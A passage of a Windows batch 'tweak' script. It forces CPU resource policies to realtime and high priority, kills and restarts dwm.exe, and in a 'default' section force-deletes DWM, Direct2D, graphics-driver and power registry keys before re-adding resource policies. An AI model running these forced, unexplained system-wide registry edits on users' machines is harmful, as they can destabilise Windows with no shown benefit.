Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedHighPriority" /v "SchedulingType" /t REG_DWORD /d "0" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "CPU" /t REG_SZ /d "UnmanagedHighPriority" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedHighPriority" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "CPU" /t REG_SZ /d "UnmanagedHighPriority" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedRealtime" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedRealtime" /v "PriorityClass" /t REG_DWORD /d "256" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedRealtime" /v "SchedulingType" /t REG_DWORD /d "0" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "CPU" /t REG_SZ /d "UnmanagedRealtime" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedRealtime" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "CPU" /t REG_SZ /d "UnmanagedRealtime" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Memory" /t REG_SZ /d "NoCap" /f
taskkill /f /im dwm.exe >nul 2>&1
start "" "dwm.exe"
echo Babydek
rem pause
rem goto menu

default
cls
reg delete "HKLM\SOFTWARE\Microsoft\Windows\Dwm" /v OneCoreNoDWMRawGameController /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows\Dwm" /v m_bufferCount /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Direct2D" /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows\DWM\Schedule" /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers\Scheduler" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "PMMEnable" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "EnablePerformanceMode" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "Capabilities" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "HwFlipPolicy" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "HwLegacyFlipPolicy" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "TdrLevel" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "TdrDelay" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "TdrDdiDelay" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "MaxFrameLatency" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "FlipOverrideMode" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "FlipQueuePolicy" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "FlipModel" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "EnableFlipDiscard" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "DisableDwmVSync" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "DWM_BUFFER_COUNT" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "DwmFlipPolicy" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "DwmQueuePolicy" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "EnableOfferReclaimOnDriver" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "ContextNoPatchMode" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcLockWatchdog" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcLockWatchdogTimeout" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcLockStatsTelemetryPeriod" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcCriticalTransitionTimeout" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcCsEntryAction" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcWcmTransitionTimeout" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcCriticalActivatorTimeout" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcActivatorClientResponseTimeout" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcActivatorClientPolicyNotificationDebounce" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcCriticalActivatorAction" /f >nul 2>&1
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Power" /v "PdcEnforceSystemIdleTimeoutOnConsoleLock" /f >nul 2>&1
Reg.exe delete "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedHighPriority" /f
Reg.exe delete "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /f
Reg.exe delete "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedRealtime" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\HardCap0" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\HardCap0" /v "SchedulingType" /t REG_DWORD /d "3" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\Paused" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\Paused" /v "SchedulingType" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapFull" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapFull" /v "SchedulingType" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapFullAboveNormal" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapFullAboveNormal" /v "PriorityClass" /t REG_DWORD /d "32768" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapFullAboveNormal" /v "SchedulingType" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapLow" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapLow" /v "SchedulingType" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapLowBackgroundBegin" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapLowBackgroundBegin" /v "PriorityClass" /t REG_DWORD /d "1048576" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\SoftCapLowBackgroundBegin" /v "SchedulingType" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedAboveNormal" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedAboveNormal" /v "PriorityClass" /t REG_DWORD /d "32768" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedAboveNormal" /v "SchedulingType" /t REG_DWORD /d "0" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ApplicationService" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ApplicationService" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ApplicationServiceNetworkSponsor" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ApplicationServiceNetworkSponsor" /v "AppServiceNetworkSponsor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ApplicationServiceNetworkSponsor" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\BackgroundAudioPlayer" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "Microphone" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "SpeechRecognition" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Cortana" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "InterruptiveUI" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "Push" /t REG_DWORD /d "1" /f
